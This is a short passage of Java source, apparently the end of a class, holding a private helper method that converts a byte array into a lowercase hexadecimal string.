    private static String hexEncode(byte[] b) {
        String digits = "0123456789abcdef";
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(digits.charAt(v >>> 4));
            sb.append(digits.charAt(v & 0x0f));
        }
        return sb.toString();
    }
}
